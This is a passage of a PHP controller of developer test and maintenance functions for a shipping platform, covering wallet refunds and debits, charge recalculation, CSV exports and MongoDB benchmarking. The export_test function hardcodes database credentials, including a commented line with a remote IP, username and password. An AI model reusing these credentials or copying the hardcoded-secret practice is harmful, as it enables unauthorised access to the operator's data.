        ));

        $response = curl_exec($curl);

        curl_close($curl);
        pr($response);
    }

    // function remove_shipments()
    // {
    //     $this->db->where('courier_billed_weight > ', 0);
    //     $this->db->where('weight_applied_date > ', 0);
    //     $this->db->limit(2000);
    //     $this->db->order_by('id', 'desc'); 

    //     $this->load->library('wallet_lib');

    //     $q = $this->db->get('order_shipping');
    //     $records = $q->result();

    //     if (!empty($records))
    //         foreach ($records as $record) { 
    //             if ($record->extra_weight_charges > 0) {
    //                 //reverse extra weight
    //                 $wallet = new Wallet_lib();
    //                 $wallet->setUserID($record->user_id);
    //                 $wallet->setAmount($record->extra_weight_charges);
    //                 $wallet->setTransactionType('credit');
    //                 $wallet->setNotes('Weight Rec. Charges Refunded');
    //                 $wallet->setTxnFor('shipment');
    //                 $wallet->setRefID($record->id);
    //                 $wallet->setTxnRef('extra_weight_refund');
    //                 $wallet->creditDebitWallet();
    //             }

    //             if ($record->rto_extra_weight_charges > 0) {
    //                 //reverse extra weight
    //                 $wallet = new Wallet_lib();
    //                 $wallet->setUserID($record->user_id);
    //                 $wallet->setAmount($record->rto_extra_weight_charges);
    //                 $wallet->setTransactionType('credit');
    //                 $wallet->setNotes('RTO Weight Rec. Charges Refunded');
    //                 $wallet->setTxnFor('shipment');
    //                 $wallet->setRefID($record->id);
    //                 $wallet->setTxnRef('rto_extra_weight_refund');
    //                 $wallet->creditDebitWallet();
    //             }

    //             $save = array(
    //                 'charged_weight' => '0',
    //                 'extra_weight_charges' => '0',
    //                 'rto_extra_weight_charges' => '0',
    //                 'courier_billed_weight' => '0',
    //                 'courier_actual_weight' => '0',
    //                 'courier_volumetric_weight' => '0',
    //                 'courier_length' => '0',
    //                 'courier_height' => '0',
    //                 'courier_breadth' => '0',
    //                 'weight_upload_date' => '0',
    //                 'weight_applied_date' => '0',
    //                 'weight_dispute_raised' => '0'
    //             );

    //             $this->db->where('id', $record->id);
    //             $this->db->set($save);
    //             $this->db->update('order_shipping');
    //             $this->db->reset_query();
    //         }
    // }


    function export_test()
    {
        // $this->load->dbutil();

        // $query = $this->db->query("SELECT * FROM order_shipping limit 1000000");
        // while ($row = $query->unbuffered_row()) {
        //     pr($row);
        // }
        // pr($query, true);
        // // $this->dbutil->csv_from_result($query);

        $mysqli  = new mysqli("localhost", "root", 'root@123', "shipping");
        //$mysqli  = new mysqli("167.71.235.19:3306", "shipadmin", '4nZh9gcU*$q2', "shipping");
        $uresult = $mysqli->query("SELECT * FROM order_shipping limit 10", MYSQLI_USE_RESULT);

        // $filename = 'Order_' . time() . '.csv';
        // header("Content-Description: File Transfer");
        // header("Content-Disposition: attachment; filename=$filename");
        // header("Content-Type: application/csv; ");
        // $file = fopen('php://output', 'w');

        // pr($uresult->fetch_assoc());
        // pr($uresult->fetch_assoc(), true);


        if ($uresult) {
            while ($row = $uresult->fetch_assoc()) {
                //fputcsv($file, $row);
            }
        }
        $uresult->close();
        //fclose($file);
        exit;
    }

    function export2()
    {
        $this->load->library('export_db');
        $export = new Export_db();
        $export->query("SELECT * FROM order_shipping limit 10");
        while ($row = $export->next()) {
            pr($row);
        }
    }

    function fulfill_test()
    {
        $start_date = strtotime('-10 days');

        $this->db->where('created >= ', $start_date);
        $this->db->where('fulfillment_error', '');
        $this->db->where('user_id', '285');
        $q = $this->db->get('order_shipping');

        $results = $q->result();
        foreach ($results as $result) {
            do_action('shipping.booked', $result->id);
        }
    }

    function process_dump($dump_id = false)
    {
        if (!$dump_id)
            return false;

        $this->load->library('orders_lib');
        $this->orders_lib->processDumpOrder($dump_id);
    }

    function process_pending_orders()
    {
        ini_set('max_execution_time', -1);
        $this->load->library('dump_lib');
        $records = $this->dump_lib->get_pending_orders();
        if (!empty($records)) {
            echo count($records);
            foreach ($records as $record) {
                do_action('order_dump.new', $record->id);
            }
        }
    }

    function checknotdeductcostb2b()
    {
        $this->load->library('admin/shipping_lib');
        $ship_id = array("1156444", "1157291", "1157583", "1157638", "1165632", "1170877", "1170948", "1173651", "1173730", "1173763", "1173791", "1173863", "1173875", "1173883", "1173901", "1173918", "1173938", "1173960", "1174363", "1174584", "1174995", "1175912", "1176633", "1177753", "1177968", "1178230", "1178231", "1178339", "1178441", "1179751", "1179825", "1180359", "1180404", "1180445", "1180479", "1180650", "1180935", "1185277", "1185455", "1186268", "1187174", "1187271", "1187272", "1190498", "1196453", "1196456", "1196475", "1197428", "1197517", "1197578", "1198651", "1198956", "1199288", "1200253", "1205476", "1205507", "1206245", "1206915", "1207006", "1207285", "1207381", "1207749", "1208201", "1208323", "1209545", "1209551", "1210617", "1212504", "1212957", "1213472", "1213753", "1213985", "1214784", "1215236", "1215860", "1216215", "1216651", "1216859", "1216887", "1216920", "1216970", "1216993", "1219078", "1219236", "1219266", "1220219", "1220319", "1220953", "1221650", "1221740", "1222390", "1223063", "1223958", "1224284", "1225589", "1226244", "1231232", "1231318", "1233673", "1233681", "1233698", "1233750", "1233848", "1233929", "1233967", "1233973", "1234021", "1234093", "1235122", "1235127", "1235149", "1235156", "1235171", "1235175", "1237454", "1237532", "1237890", "1239291", "1239689", "1239696", "1239818", "1240504", "1240614");
        $shipment = [];
        $this->load->library('orders_lib');
        $this->load->library('courier_lib');
        $this->load->library('warehouse_lib');
        $this->load->library('admin/user_lib');
        $this->load->library('Cargo_pricing_extra_lib');
        $filename = 'B2B_NoCost_Deduction' . date('d-m-Y') . '.csv';
        header("Content-Description: File Transfer");
        header("Content-Disposition: attachment; filename=$filename");
        header("Content-Type: application/csv; ");
        $file = fopen('php://output', 'w');
        $header = array("Shipment ID", "Amount");
        fputcsv($file, $header);
        foreach ($ship_id as $val) {
            $shipment[] = $this->shipping_lib->cutchagres($val);
        }

        foreach ($shipment as $shp) {
            $order = $this->orders_lib->getByID($shp->ord_id);
            $courier = $this->courier_lib->getByID($shp->courier_id);
            $warehouse = $this->warehouse_lib->getByID($shp->warehouse_id);
            $user = $this->user_lib->getByID($order->user_id);
            $no_of_boxes  = isset($order->no_of_boxes) ? $order->no_of_boxes : 1;
            $courier_charges = 0;
            $pricing = new Cargo_pricing_extra_lib();
            $pricing->setPlan($user->cargo_pricing_plan);
            $pricing->setCourier($shp->courier_id);
            $pricing->setOrderId($shp->order_id);
            $pricing->setNoBox($no_of_boxes);
            $pricing->setShipmentId($shipment->id); /// add this

            if (strtolower($shp->order_payment_type) == 'reverse') {
                $pricing->setOrigin($shp->shipping_zip);
                $pricing->setDestination($warehouse->zip);
                $pricing->setType('reverse');
            } else {
                $pricing->setOrigin($warehouse->zip);
                $pricing->setDestination($order->shipping_zip);
            }
            $bille_weight      = round(($shp->courier_billed_weight / 1000), 2);
            $calculated_weight = round(($shp->calculated_weight / 1000), 2);
            $final_weight = ceil($bille_weight) - ceil($calculated_weight);
            $f_weight = $final_weight * 1000;
            $shipping_cost = array();
            if (!empty($f_weight)) {
                $pricing->setOldWeight($calculated_weight);
                $pricing->setWeight($f_weight);
                $shipping_cost = $pricing->frB2bCalculateCost();
            }

            if (!empty($shipping_cost)) {

                $courier_charges += $shipping_cost['total'];
            }

            $chargeable_amount = $courier_charges;
            $row = array(
                $shp->shipment_id,
                $chargeable_amount,
            );
            fputcsv($file, $row);
        }
        fclose($file);
        exit;
        die;
    }

    function checknotdeductcostb2c()
    {
        $this->load->library('admin/shipping_lib');
        $ship_id = array("762066", "853993", "746666", "601394", "785209", "690622", "854497", "596472", "877951", "851369", "723270", "585036", "583064", "785127", "851898", "872315", "667074", "746744", "599841", "827454", "761085", "617182", "767833", "790293", "726059", "640148", "751065", "783007", "783166", "849505", "872172", "795664", "797133", "751715", "796482", "758325", "838285", "852395", "871584", "596461", "580839", "790548", "622206", "766998", "872160", "790896", "796305", "601437", "849497", "795368", "854378", "584818", "727991", "584815", "822374", "824041", "599654", "758165", "726060", "793682", "877375", "589196", "728970", "793598", "583722", "599655", "717094", "599693", "796404", "827448", "844290", "878156", "603088", "833466", "827447", "690614", "785134", "790558", "877894", "877561", "750886", "768342", "585008", "589335", "719162", "690695", "749834", "796364", "878158", "855872", "727990", "583051", "853376", "851113", "582353", "589310", "796331", "588248", "583048", "871564", "584008", "599667", "872171", "859584", "760876", "790296", "872188", "854239", "866688", "601439", "856505", "585100", "751055", "804688", "585026", "758508", "599692", "584038", "827370", "726057", "581156", "690433", "766999", "825396", "611690", "583717", "871186", "758323", "728720", "878161", "793810", "789689", "848154", "690613", "599752", "871225", "760497", "825670", "729345", "856809", "852049", "690624", "852382", "599609", "845777", "729058", "765065", "790884", "872190", "859877", "599568", "793493", "871049", "877472", "783106", "619463", "597274", "589093", "760508", "878155", "692892", "871731", "599078", "723278", "823970", "790291", "585101", "852259", "856811", "579844", "886718", "891588", "898585", "750639", "767889", "771304", "767906", "823936", "825652", "761941", "783976", "823933", "577498", "602638", "820343", "870430", "621049");
        $shipment = [];
        $this->load->library('admin/orders_lib');
        $this->load->library('courier_lib');
        $this->load->library('warehouse_lib');
        $this->load->library('admin/user_lib');
        $filename = 'B2C_NoCost_Deduction' . date('d-m-Y') . '.csv';
        header("Content-Description: File Transfer");
        header("Content-Disposition: attachment; filename=$filename");
        header("Content-Type: application/csv; ");
        $file = fopen('php://output', 'w');
        $header = array("Shipment ID", "Order id", "Seller Id", "AWB Number", "Shipment Status", "Courier Fees", "COD Fees", "TOTAL Fees", "Charged Weight", "Extra Weight Charges", "RTO Charges", "Zone", "Courier Billed Weight", "Courier Actual Weight", "Courier Volumetric Weight", "Calculated Weight", "Updated Charges", "Courier Mode", "business Type", "Order Type", "Order Amount", "Payment Type", "Pickup Pincode", "Destination Pincode", "Package Weight", "Package Length", "Package Height", "Package Breadth", "Pricing Plan", "Cargo Pricing Plan", "franchise", "Charge Deduction");
        fputcsv($file, $header);
        foreach ($ship_id as $val) {
            $shipment[] = $this->shipping_lib->cutchagres($val);
        }
        foreach ($shipment as $shp) {
            $order = $this->orders_lib->getByID($shp->order_id);
            $courier = $this->courier_lib->getByID($shp->courier_id);
            $warehouse = $this->warehouse_lib->getByID($shp->warehouse_id);
            $user = $this->user_lib->getByID($order->user_id);
            $this->load->config('pricing');
            //  common lib get parent and child couries types NY
            $this->load->library('Common_types_lib');
            $types_data = $this->common_types_lib->common_types_data($order->user_id, $order);
            if (!empty($types_data['customer']->child_pricing_plan_id)) {
                $this->load->library('child_pricing_lib');
                $pricing = new Child_pricing_lib();
                $pricing->setChildPlan($types_data['customer']->child_pricing_plan_id);
            } else {
                $this->load->library('pricing_lib');
                $pricing = new Pricing_lib();
                $pricing->setFranchisePlan($user->franchise_pricing_plan);
            }

            $pricing->setPlan($user->pricing_plan);
            $pricing->setCourier($shp->courier_id);
            $pricing->setUserFranchise($user->is_franchise);
            $pricing->setBaseFreight($shp->base_freight);
            $pricing->setRtoFreight($shp->base_rto_freight);
            $pricing->setExtraFreight($shp->base_add_weight_freight);
            if (strtolower($order->order_payment_type) == 'reverse') {
                $pricing->setOrigin($order->shipping_zip);
                $pricing->setDestination($warehouse->zip);
                $pricing->setType('reverse');
            } else {
                $pricing->setOrigin($warehouse->zip);
                $pricing->setDestination($order->shipping_zip);
            }
            $pricing->setWeight($shp->charged_weight);
            $shipping_cost = $pricing->calculateCost();
            if (empty($shipping_cost))
                return false;
            $chargeable_amount = $shipping_cost['courier_charges'];
            $old_shipping_charges = $shp->courier_fees;
            $this->load->library('wallet_lib');
            $old_shipping_charges = $shp->courier_fees;
            $old_extra_charges = $shp->extra_weight_charges;
            $new_extra_charges = round($chargeable_amount - $old_shipping_charges, 2);
            $row = array(
                $shp->shipment_id,
                $shp->order_id,
                $shp->seller_id,
                $shp->awb_number,
                $shp->ship_status,
                $shp->courier_fees,
                $shp->cod_fees,
                $shp->total_fees,
                $shp->charged_weight,
                $shp->extra_weight_charges,
                $shp->rto_charges,
                $shp->zone,
                $shp->courier_billed_weight,
                $shp->courier_actual_weight,
                $shp->courier_volumetric_weight,
                $shp->calculated_weight,
                $shp->updated_charges,
                $shp->courier_mode,
                $shp->bt_type,
                $shp->ortp,
                $shp->order_amount,
                $shp->order_payment_type,
                $shp->pickup_pincode,
                $shp->destination_pincode,
                $shp->package_weight,
                $shp->package_length,
                $shp->package_height,
                $shp->package_breadth,
                $shp->pricing_plan,
                $shp->cargo_pricing_plan,
                $shp->is_franchise,
                $new_extra_charges,
            );
            fputcsv($file, $row);
        }
        fclose($file);
        exit;
        die;
        $this->save['pending_weight_charges'] = '0';
        $this->save['charged_weight'] = $shipment->courier_billed_weight;

        $this->releaseHoldRemittance();

        if ($old_extra_charges <= 0 && $new_extra_charges > 0) {

            return $this->applyNewExtraWeightCharges($new_extra_charges);
        }
        return $this->adjustExtraWeightCharges($new_extra_charges);
    }

    function debitshipmentcharges($ship_id = false)
    {
        $this->load->library('shipping_lib');

        $status = 0;
        $shippingIds = $this->shipping_lib->getAllShippingIdsByStatus($status);

        foreach ($shippingIds as $shippingId) {
            $ship_id = $shippingId->shipping_id;

            if (!$ship_id)
                return false;


            $total = $this->shipping_lib->countuncutShipmentchagres($ship_id);
            if (empty($total)) {
                $update_tbl = array(
                    'status' => 2,
                    'message' => 'Shipment Charges Already debit',
                );
                // echo "Shipment Charges Already debit...";
                // die;
            } else {

                $this->load->config('pricing');
                //  common lib get parent and child couries types NY
                $this->load->library('Common_types_lib');
                $types_data = $this->common_types_lib->common_types_data($total->user_id, $total);

                if (!empty($types_data['customer']->child_pricing_plan_id)) {
                    $this->load->library('child_pricing_lib');
                    $pricing = new Child_pricing_lib();
                    $pricing->setChildPlan($types_data['customer']->child_pricing_plan_id);
                } else {
                    $this->load->library('pricing_lib');
                    $pricing = new Pricing_lib();
                    $pricing->setFranchisePlan($total->franchise_pricing_plan);
                }
//pr($total,1);
                $pricing->setPlan($total->pricing_plan);
                $pricing->setCourier($total->courier_id);
                $pricing->setUserFranchise($total->is_franchise);
                $pricing->setBaseFreight($total->base_freight);
                $pricing->setRtoFreight($total->base_rto_freight);
                $pricing->setExtraFreight($total->base_add_weight_freight);
                $pricing->setOrigin($total->pickup_pincode);
                $pricing->setDestination($total->destination_pincode);
                $pricing->setType($total->order_payment_type);
                $pricing->setWeight($total->charged_weight);
                $shipping_cost = $pricing->calculateCost();


                pr($shipping_cost); 
                if (!empty($shipping_cost)) {
                    $update = array(
                        'courier_fees' => $shipping_cost['courier_charges'],
                        'cod_fees' => $shipping_cost['cod_charges'],
                        'total_fees' => $shipping_cost['total'],
                        'zone' => $shipping_cost['zone'],
                        'calculated_weight' => $shipping_cost['calculated_weight'],
                        'cargo_charges' => !empty($shipping_cost['cargo_charges']) ? $shipping_cost['cargo_charges'] : '',
                        'order_type' => $total->order_type,
                        'business_type' => $total->business_type,
                        'base_freight' =>  !empty($shipping_cost['base_freight']) ? $shipping_cost['base_freight'] : '',
                        'base_rto_freight' =>  !empty($shipping_cost['base_rto_freight']) ? $shipping_cost['base_rto_freight'] : '',
                        'base_add_weight_freight' => !empty($shipping_cost['base_add_weight_freight']) ? $shipping_cost['base_add_weight_freight'] : '',
                    );
                    if ($shipping_cost['courier_charges'] > 0) {
                        $wallet = new Wallet_lib(array('user_id' => $total->user_id));
                        $wallet->setAmount($shipping_cost['courier_charges']);
                        $wallet->setTransactionType('debit');
                        $wallet->setNotes('Freight Charges');
                        $wallet->setRefID($ship_id);
                        $wallet->setTxnFor('shipment');
                        $wallet->setTxnRef('freight');

                        //deduct wallet for fees
                        $wallet->creditDebitWallet();
                    }
                    if ($shipping_cost['cod_charges'] > 0) {
                        $wallet = new Wallet_lib(array('user_id' => $total->user_id));
                        $wallet->setAmount($shipping_cost['cod_charges']);
                        $wallet->setTransactionType('debit');
                        $wallet->setNotes('COD Charges');
                        $wallet->setRefID($ship_id);
                        $wallet->setTxnFor('shipment');
                        $wallet->setTxnRef('cod');
                        //deduct wallet for fees
                        $wallet->creditDebitWallet();
                    }
                    $value = $this->shipping_lib->updateshipmentchagres($ship_id, $update);
                    if ($value == true) {
                                    // update tbl shipping ids
                        $update_tbl = array(
                            'status' => 1,
                            'message' => 'Charged Successfully',
                        );
                        // echo "Charged Successfully..";
                        // die;
                    }
                } else {
                    $update_tbl = array(
                        'status' => 3,
                        'message' => 'Please check Pickup and Destination Pincode in Pickup Delivery Zone Table',
                    );
                    // echo "Please check Pickup and Destination Pincode in Pickup Delivery Zone Table";
                    // die;
                }
            }

            $this->shipping_lib->updateTblShippingById($shippingId->id, $update_tbl);
        }
    }

    function allocation()
    {
        $this->load->library('allocation_lib');
        $allocation = new Allocation_lib();

        $allocation->setUserID(574);

        $allocation->setProductName('Test product Name');
        $allocation->setProductSKU('SKU001');

        $allocation->setPaymentMode('cod');
        $allocation->setOrderAmount(1100);

        $allocation->setPickupPincode(122001);
        $allocation->setDeliveryPincode(123001);

        $allocation->setWeight(500);

        $allocation->setSkipCourier(15);
        $allocation->setSkipCourier(1);

        pr($allocation->getMathchingRule());
        pr($allocation->getRuleBasedCourier());
    }

    // function refund_double_charges()
    // {
    //     $this->load->library('wallet_lib');
    //     $query = $this->db->query("SELECT *, count(*) FROM `wallet_history` where created > 1600148444 and txn_for = 'shipment' group by ref_id, notes having count(*) > 1 order by id desc");
    //     if (!empty($query->result_object())) {
    //         foreach ($query->result_object() as $q) {
    //             $wallet = new Wallet_lib(array('user_id' => $q->user_id));
    //             $wallet->setAmount($q->amount);
    //             $wallet->setTransactionType('credit');
    //             $wallet->setNotes('Duplicate ' . $q->notes . ' refunded');
    //             $wallet->setRefID($q->ref_id);
    //             $wallet->setTxnFor('shipment');
    //             $wallet->setTxnRef('freight');

    //             //deduct wallet for fees
    //             $wallet->creditDebitWallet();
    //         }
    //     }
    // }

    function create_lead($user_id = false)
    {
        if (!$user_id)
            return false;

        $this->load->library('user_lib');

        echo $this->user_lib->create_lead($user_id);
    }

    function process_allocation($shipment_id = false)
    {
        if (!$shipment_id)
            return false;
        $this->load->library('shipping_lib');
        $this->shipping_lib->routeProcessingShipment($shipment_id);
    }

    function baba_awb()
    {
        $awbs = file_get_contents('https://www.babaexpress.tech/uat/nimbus/api/fetchwaybill?count=100&type=Prepaid');
        pr($awbs);
        $awbs = json_decode($awbs);
        foreach ($awbs->success_msg as $awb) {
            echo $awb->awb_no . '<br/>';
        }
    }

    function changewoostatus($shipment_id)
    {
        $this->load->library('shipping_lib');
        $this->shipping_lib->pushWordpressMultipleStatus($shipment_id);
    }

    function mongo()
    {
        ini_set('max_execution_time', 12000);
        //$collection = (new MongoDB\Client)->shipping->orders;

        $order = (new MongoDB\Client)->shipping->orders;
        $shipment = (new MongoDB\Client)->shipping->shipments;
        //==========join query start=============

        // $aggregate[] = [
        //     '$lookup' => [
        //         'from' => 'orders',
        //         'localField' => 'parent_id',
        //         'foreignField' =>  '_id',
        //         'as' => 'orderData'
        //     ]
        // ];
        // $aggregate[] = ['$unwind' => '$orderData'];

        // //$aggregate[] = ['$sort' => ['created' => -1]];
        // $aggregate[] = ['$limit' => 500000000];


        //=========join query end=========

        //===========sum of price start================
        // $aggregate[] = ['$match' => [
        //     'created' => ['$gte' => 1601490600, '$lte' => 1604168999],
        //     'ship_status' => ['$nin' => ['cancelled', 'new']]
        // ]];

        // $aggregate[] = ['$group' => [
        //     '_id' => '',
        //     'courier_fees' => ['$sum' => '$courier_fees']
        // ]];

        // $aggregate[] = ['$project' => [
        //     '_id' => 0,
        //     'TotalAmount' => '$courier_fees'
        // ]];
        //===========sum of price end================
        //=============group by user id start===============
        // $aggregate[] = ['$match' => [
        //     'created' => ['$gte' => 1601490600, '$lte' => 1604168999],
        //     'ship_status' => ['$nin' => ['cancelled', 'new']]
        // ]];

        // $aggregate[] = ['$group' => [
        //     '_id' => '$user_id',
        //     'courier_fees' => ['$sum' => '$courier_fees']
        // ]];

        //==========group by user id end==========

        //=======group by user id and shipment status start ========
        // $aggregate[] = ['$match' => [
        //     'created' => ['$gte' => 1601490600, '$lte' => 1604168999],
        //     'ship_status' => ['$nin' => ['cancelled', 'new']]
        // ]];

        // $aggregate[] = ['$project' => [
        //     '_id' => 0,
        //     'user_id' => 1,
        //     'bookedTotal' => [
        //         '$cond' => [
        //             ['$eq' =>  ['$ship_status', 'booked']], 1, 0
        //         ]
        //     ],
        //     'intransitTotal' => [
        //         '$cond' => [
        //             ['$eq' =>  ['$ship_status', 'in transit']], 1, 0
        //         ]
        //     ],
        //     'pendingTotal' => [
        //         '$cond' => [
        //             ['$eq' =>  ['$ship_status', 'pending pickup']], 1, 0
        //         ]
        //     ],
        //     'ofdTotal' => [
        //         '$cond' => [
        //             ['$eq' =>  ['$ship_status', 'out for delivery']], 1, 0
        //         ]
        //     ],
        //     'delivered' => [
        //         '$cond' => [
        //             ['$eq' =>  ['$ship_status', 'delivered']], 1, 0
        //         ]
        //     ]
        // ]];

        // $aggregate[] = ['$group' => [
        //     '_id' => '$user_id',
        //     'total' => ['$sum' => 1],
        //     'booked_total' => ['$sum' => '$bookedTotal'],
        //     'int_total' => ['$sum' => '$intransitTotal'],
        //     'pending_total' => ['$sum' => '$pendingTotal'],
        //     'ofd_total' => ['$sum' => '$ofdTotal'],
        //     'delivered_total' => ['$sum' => '$delivered'],
        // ]];

        // $aggregate[] = ['$sort' => [
        //     'total' => -1,
        // ]];


        //=======group by user id and shipment status end========




        // echo json_encode($aggregate);

        // $cursor = $shipment->aggregate($aggregate);

        // $i = 0;
        // foreach ($cursor as $document) {
        //     $i++;
        // }
        // echo $i;
        // exit;


        // $count = new MongoDB\Operation\Count(
        //     $collection->getDatabaseName(),
        //     $collection->getCollectionName(),
        //     ['order_payment_type' => 'COD']
        // );

        // $result = $collection->explain($count);

        // pr($result);
        // exit;
        // $result = $collection->createIndex(['created' => 1, 'order_payment_type' => 1]);
        // pr($result, true);


        // $this->db->limit(1000000000);
        // $this->db->from('order_shipping');
        // $query =   $this->db->get_compiled_select();

        // $this->load->library('export_db');

        // $export = new Export_db();
        // $export->query($query);

        // $field_type = array(
        //     'id' => 'integer',
        //     'user_id' => 'integer',
        //     'order_id' => 'integer',
        //     'courier_id' => 'integer',
        //     'warehouse_id' => 'integer',
        //     'rto_warehouse_id' => 'integer',
        //     'created' => 'integer',
        //     'remittance_id' => 'integer',
        //     'courier_fees' => 'double',
        //     'cod_fees' => 'double',
        //     'total_fees' => 'double',
        // );

        // while ($record = $export->next()) {
        //     foreach ($record as  $key => $value) {
        //         if (array_key_exists($key, $field_type)) {
        //             switch ($field_type[$key]) {
        //                 case 'integer':
        //                     $record->{$key} = (int) $value;
        //                     break;
        //                 case 'double':
        //                     $record->{$key} = (float) $value;
        //                     break;
        //                 default:
        //             }
        //         }
        //     }
        //     $cursor = $order->findOne(['id' => $record->order_id]);
        //     if (!empty($cursor)) {
        //         $record->parent_id = $cursor->_id;
        //     }
        //     $shipment->insertOne($record);
        // }

        // exit;
        // $aggregate[] = [
        //     '$group' => [
        //         '_id' => [
        //             'order_payment_type' => '$order_payment_type',
        //             'created' => array('$sum' => 1)
        //         ],
        //     ],
        // ];


        // $cursor = $collection->aggregate($aggregate);
        // foreach ($cursor as $document) {
        //     pr($document);
        // }
        // exit;

        $this->benchmark->mark('start');

        $array = array();

        echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
        $cursor = $shipment->find(['created' => ['$gte' => 1571133923, '$lte' => 1606398468], 'remittance_id' => ['$gt' => 0]], ['limit' => 0, 'skip' => 0, 'sort' => ['created' => -1]]);
        echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
        //echo $count = $shipment->count(['created' => ['$gte' => 1571133923, '$lte' => 1606398468]], ['limit' => 0, 'skip' => 0, 'sort' => ['created' => -1]]);
        //echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";

        //$cursor = $shipment->find([], ['limit' => 50]);
        $this->benchmark->mark('fetched');
        echo 'Mongo fetched - ' . $this->benchmark->elapsed_time('start', 'end') . '<br/>';
        $i = 0;
        foreach ($cursor as $document) {
            //$array[] = $document;
            //echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
            //echo $document->created . '<br/>';
            $i++;
        }
        //pr($array);

        echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
        $new_arry = $array;
        echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
        $array = [];
        echo "Stage 1: Mem usage is: ", memory_get_usage(), "<br/>";
        $this->benchmark->mark('loop_end');
        echo 'Loop END - ' . $this->benchmark->elapsed_time('start', 'loop_end') . '<br/>';
        echo $i;
    }

    // function deleteDuplicateTracking($awb = false)
    // {

    //     ini_set('max_execution_time', '60000');
    //     // if (!$awb)
    //     //     die('No records found');

    //     // $this->load->library('tracking_lib');

    //     // $this->tracking_lib->deleteDuplicateForAWB($awb);

    //     $this->db->select('id');
    //     $this->db->where('tracking_moved', '0');

    //     $this->db->order_by('id', 'asc');

    //     $this->db->from('order_shipping');

    //     $this->db->limit(100000);

    //     $query =   $this->db->get_compiled_select();

    //     $this->load->library('export_db');

    //     $export = new Export_db();
    //     $export->query($query);

    //     $i = 0;
    //     while ($r = $export->next()) {
    //         $i++;
    //         //echo $r->awb_number . '<br/>';
    //         do_action('tracking.delete_duplicate', $r->id);
    //     }

    //     echo $i;


    //     echo 'Success';
    // }

    // function deleteDuplicateTrackingDateRange($start_date = false, $end_date = false)
    // {
    //     ini_set('max_execution_time', '600');

    //     if (!$start_date || !$end_date)
    //         return false;

    //     $this->db->select('awb_number');
    //     $this->db->where('created >= ', $start_date);
    //     $this->db->where('created <= ', $end_date);
    //     $this->db->where('awb_number !=', '');

    //     $this->db->order_by('id', 'desc');


    //     $this->db->from('order_shipping');

    //     $query =   $this->db->get_compiled_select();

    //     $this->load->library('export_db');

    //     $export = new Export_db();
    //     $export->query($query);

    //     while ($r = $export->next()) {
    //         //echo $r->awb_number . '<br/>';
    //         do_action('tracking.delete_duplicate', $r->awb_number);
    //     }
    // }


    function revertLostCases()
    {
        $awb_numbers = array();

        exit;

        $this->load->library('shipping_lib');

        foreach ($awb_numbers as $awb => $cn_amount) {
            //reverse lost CN
            $shipment = $this->shipping_lib->getByAWB($awb);

            $update = array();
            if (empty($shipment)) {
                continue;
            }

            if ($shipment->lost_cn_issued != 1) {
                continue;
            }

            $wallet = new Wallet_lib();
            $wallet->setUserID($shipment->user_id);
            $wallet->setAmount($cn_amount);
            $wallet->setTransactionType('debit');
            $wallet->setNotes('Reverse - CN against lost shipment');
            $wallet->setTxnFor('shipment');
            $wallet->setRefID($shipment->id);
            $wallet->setTxnRef('lost_cn');
            $wallet->creditDebitWallet();
            $update['lost_cn_issued'] = '0';
            $this->shipping_lib->update($shipment->id, $update);
        }
        echo 'yes';
    }

    function apply_weight_temp()
    {
        $this->load->library('admin/apply_weight');
        $this->load->library('admin/shipping_lib');

        $awbs = array();

        foreach ($awbs as $awb) {

            $shipment = $this->shipping_lib->getByAWB($awb);
            if (empty($shipment))
                continue;

            $apply_weight = new Apply_weight();
            $apply_weight->setShipmentID($shipment->id);
            $apply_weight->setWonBy('courier');
            $apply_weight->applyAndSavePendingWeightCharges();
        }
    }

    function rec_wallet_history($seller_id = false)
    {
        ini_set('max_execution_time', 12000);

        if (!$seller_id)
            return false;

        $this->db->where('user_id', $seller_id);
        $this->db->order_by('id', 'asc');

        $this->db->from('wallet_history');

        $query = $this->db->get_compiled_select();

        $this->load->library('export_db');

        $export = new Export_db();
        $export->query($query);

        $start = 0;
        while ($r = $export->next()) {
            $start = ($r->type == 'credit') ? $start + $r->amount : $start - $r->amount;
            $update = array(
                'balance_after' => round($start, 2)
            );
            $this->db->where('id', $r->id);
            $this->db->set($update);
            $this->db->update('wallet_history');
        }
    }

    function getCargoTariffCardCSV()
    {
        echo 'File not exists.';
        exit;

        $filepath = "assets/cargo_tariff_card.csv";
        if (!file_exists($filepath)) {
            echo 'File not exists.';
            exit;
        }

        $row = $i = 0;
        $zeroRow = [];
        $allData = [];

        $filename = 'cargo_tariff_card_' . time() . '.csv';
        header("Content-Description: File Transfer");
        header("Content-Disposition: attachment; filename=$filename");
        header("Content-Type: application/csv;");
        $fw = fopen('php://output', 'w');

        $header = ['pickup', 'destination', 'rate'];
        fputcsv($fw, $header);

        if (($handle = fopen($filepath, "r")) !== FALSE) {
            while (($data = fgetcsv($handle, 1000, ",")) !== FALSE) {
                if ($row == 0) {
                    $zeroRow = $data;
                } else {
                    $num = count($data);
                    if (count($zeroRow) == $num) {
                        for ($c = 1; $c < $num; $c++) {
                            $rowData = [];
                            $rowData['pickup'] = $data[0];
                            $rowData['destination'] = $zeroRow[$c];
                            $rowData['rate'] = $data[$c];

                            $allData[$i] = $rowData;
                            $i++;

                            fputcsv($fw, $rowData);
                        }
                    }
                }

                $row++;
            }

            fclose($handle);
        }
    }

    function updatePaymentDetails()
    {
        $this->load->library('shipping/xpressbees_new');
        $xb = new Xpressbees_new(array('mode' => 'surface'));
        $data = $xb->updatePaymentDetails();
        pr($data);
        die;
    }

    function emailtest()
    {
        $this->load->library('email_lib');
        $email = new Email_lib();
        //pr($email);die;
        //$email->attach('assets/ndr/' . $filename);
        $email->to('vikalps@nimbuspost.com');
        $email->from('wallet@xpressbees.in');
        //$email->set_cc($this->config->item('seller_report_send_cc_email'));
        $email->subject("Xpressbees Seller Report Dt. " . date('d-M-Y'));
        $email->message('hello');
        $result = $email->send();
        pr($result, 1);
    }

    function logTest()
    {
        $user_id = $this->session->userdata('user_info')->user_id;
        $json_data = array(
            'log check' => 'Log testing',
        );

        $log = new Logs();
        $log->create('Filters', 'Request Data', $json_data, $user_id);
    }

    // function userlogFile($user_id = false)
    // {
    //     if (!$user_id)
    //         return false;

    //     $this->db->where('user_id', $user_id);
    //     $q = $this->db->get( $this->user_logs);

    //     $data_logs = $q->result();

    //     $data['logs'] = $data_logs;

    //     $this->load->view('log/view', $data);
